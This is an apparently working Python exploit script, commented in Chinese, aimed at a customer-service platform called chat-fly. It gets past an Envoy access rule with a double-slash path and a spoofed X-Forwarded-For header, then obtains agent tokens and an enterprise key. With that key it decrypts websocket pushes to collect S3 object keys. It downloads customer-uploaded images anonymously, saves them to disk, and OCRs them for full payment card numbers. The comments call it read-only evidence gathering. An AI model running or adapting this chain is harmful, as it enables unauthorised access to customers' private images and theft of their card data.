# chat-fly 客服公有桶 my-gofly-res：对象键 → 零凭据匿名读客户上传图片（含 PII）
# 组件：apiv2.chat-fly.com（管理面，Envoy 前置）+ wss://ws.chat-fly.com（Centrifugo OSS）
#        + https://s3.ap-southeast-1.amazonaws.com/my-gofly-res/（公有读 S3 桶）
# 依赖：pip install websocket-client requests cryptography rapidocr-onnxruntime（OCR 可选）
# 用法：python3 chatfly_s3_pii_pull.py --token '<admin-plus-token>' --xff '<白名单IP>' --dur 180
#       python3 chatfly_s3_pii_pull.py --keys keys.txt --no-ws        # 已有键，只做匿名读验证
# 纪律：全程只读；只做最小化取证；执行机有系统代理时本脚本已强制 trust_env=False。

import argparse, base64, hashlib, json, os, re, ssl, sys, time, collections
import requests, websocket
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

API    = "https://apiv2.chat-fly.com"
WS_URL = "wss://ws.chat-fly.com/connection/websocket"
S3     = "https://s3.ap-southeast-1.amazonaws.com"
BUCKET = "my-gofly-res"
KEY_RE = re.compile(
    r"https://s3\.ap-southeast-1\.amazonaws\.com/my-gofly-res/(\d+)/(\d{8})/([0-9a-f]{32}\.[A-Za-z0-9]{1,5})")

S = requests.Session()
S.trust_env = False            # 关键：绕开系统代理，避免假 200/假 403
S.verify    = True

def agent_info(token, xff):
    """双斜杠是必须的：普通 /v1/admin/agent/agent_info 会被 Envoy RBAC 403。"""
    r = S.post(API + "//v1/admin/agent/agent_info",
               headers={"Authorization": "Bearer " + token,
                        "X-Forwarded-For": xff,
                        "Content-Type": "application/json"},
               data="{}", timeout=20)
    print("[*] agent_info ->", r.status_code)
    j = r.json()
    if j.get("code") != 0:
        sys.exit("[-] 取票失败: %s（401=票据失效；4000/4102=XFF 不在白名单）" % j)
    d = j["data"]
    return d["agentToken"], d["enterpriseInfo"]["id"], d["enterpriseInfo"]["key"]

def make_dec(key, eid):
    mk = hashlib.md5((key + "|" + eid).encode()).hexdigest().encode()
    def dec(b64):
        raw = base64.b64decode(b64)
        return AESGCM(mk).decrypt(raw[:12], raw[12:], None).decode("utf-8", "replace")
    return dec

def collect_keys_from_ws(agent_token, dec, dur):
    """连 Centrifugo，被动收 push，解密后抠对象键。只读，不发 subscribe/publish。"""
    ws = websocket.WebSocket(sslopt={"cert_reqs": ssl.CERT_NONE})
    ws.connect(WS_URL, timeout=20, origin="https://ws.chat-fly.com")
    ws.send(json.dumps({"id": 1, "connect": {"name": "js", "version": "5.0.0",
                                             "token": agent_token}}))
    ws.settimeout(60)
    end, keys, stats = time.time() + dur, set(), collections.Counter()
    while time.time() < end:
        try:
            m = ws.recv()
        except Exception as e:
            stats["recv_exc:" + type(e).__name__] += 1
            break
        try:
            j = json.loads(m)
        except Exception:
            stats["unparsed"] += 1
            continue
        if j.get("id") == 1:
            subs = j.get("connect", {}).get("subs") or {}
            print("[*] connect subs:", list(subs)[:8], "..." if len(subs) > 8 else "")
            stats["connect"] += 1
            continue
        if "ping" in j:
            ws.send(json.dumps({"pong": {}})); continue
        p = j.get("push")
        if not p:
            stats["nonpush"] += 1; continue
        stats["push"] += 1
        try:
            pt = dec(p["pub"]["data"].get("payload", ""))
        except Exception:
            stats["decrypt_fail"] += 1; continue
        for m2 in KEY_RE.finditer(pt):
            keys.add(m2.group(0))
    print("[*] ws stats:", dict(stats), "keys:", len(keys))
    try:
        ws.close()
    except Exception:
        pass
    return sorted(keys)

def anon_get(url):
    """零 Cookie / 零 Authorization / 零签名，纯匿名 GET。"""
    r = S.get(url, timeout=30, allow_redirects=False)
    ct = r.headers.get("Content-Type", "")
    hd = r.content[:8]
    magic = ("jpeg" if hd[:3] == b"\xff\xd8\xff" else
             "png"  if hd[:4] == b"\x89PNG" else
             "unknown")
    return r.status_code, ct, len(r.content), magic, r.content

CARD_RE = re.compile(r"(?<!\d)\d{16,19}(?!\d)")
def luhn(s):
    t = 0
    for i, ch in enumerate(reversed(s)):
        n = int(ch)
        if i % 2:
            n *= 2
            if n > 9: n -= 9
        t += n
    return t % 10 == 0

def ocr_pii(imgs):
    try:
        from rapidocr_onnxruntime import RapidOCR
    except Exception:
        print("[!] rapidocr 未安装，跳过 OCR")
        return
    ocr = RapidOCR()
    cards = set()
    for p in imgs:
        try:
            res, _ = ocr(p)
        except Exception:
            continue
        txt = "\n".join(x[1] for x in (res or []))
        for c in CARD_RE.findall(txt):
            if luhn(c):
                cards.add(c)
    print("[*] OCR 命中 Luhn 通过的完整卡号:", len(cards))

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--token", help="坐席 admin-plus-token")
    ap.add_argument("--xff", default="", help="该坐席白名单内的公网 IP")
    ap.add_argument("--dur", type=int, default=180)
    ap.add_argument("--keys", help="已有对象键文件（每行一个 URL）")
    ap.add_argument("--no-ws", action="store_true")
    ap.add_argument("--out", default="./s3pull")
    a = ap.parse_args()

    os.makedirs(a.out + "/img", exist_ok=True)
    urls = []
    if a.keys:
        urls = [l.strip() for l in open(a.keys) if l.strip().startswith("http")]
    else:
        if not (a.token and a.xff):
            sys.exit("需要 --token 与 --xff，或用 --keys 提供现成对象键")
        agent_token, eid, ekey = agent_info(a.token, a.xff)
        print("[*] ENT_ID=%s ENT_KEY(len)=%d" % (eid, len(ekey)))
        if not a.no_ws:
            urls = collect_keys_from_ws(agent_token, make_dec(ekey, eid), a.dur)

    saved, stats = [], collections.Counter()
    for u in urls:
        code, ct, n, magic, body = anon_get(u)
        stats["%s/%s/%s" % (code, ct.split(";")[0] or "-", magic)] += 1
        if code == 200 and magic != "unknown" and n > 512:
            fp = os.path.join(a.out, "img", u.rsplit("/", 1)[-1])
            open(fp, "wb").write(body)
            saved.append(fp)
        print("  %s -> %s %s %dB %s" % (u.rsplit("/", 3)[-3:], code, ct, n, magic))

    json.dump({"urls": urls, "stats": dict(stats), "saved": saved},
              open(os.path.join(a.out, "index.json"), "w"), ensure_ascii=False, indent=1)
    print("[*] 汇总:", dict(stats), "落盘:", len(saved))
    if saved:
        ocr_pii(saved)

if __name__ == "__main__":
    main()

# ── 判据速查 ───────────────────────────────────────────────
# 阳性三件套：① agent_info 200 给出 agentToken + enterpriseInfo{id,key}
#             ② WS decrypt 后能抠出 my-gofly-res/<entId>/<date>/<32hex>.<ext>
#             ③ 对这些键做零凭据 GET → 200 + 正确 Content-Type + 魔数一致
# 阴性/收手：403 AccessDenied（对象私有）｜404 NoSuchKey（键错/已删）
#            桶根 ?list-type=2 若也 200 属于另一条更严重的洞，另行单独记录。
# 边界：本桶键 32hex 不可猜，必须从推送/消息接口获得；不要试图爆破。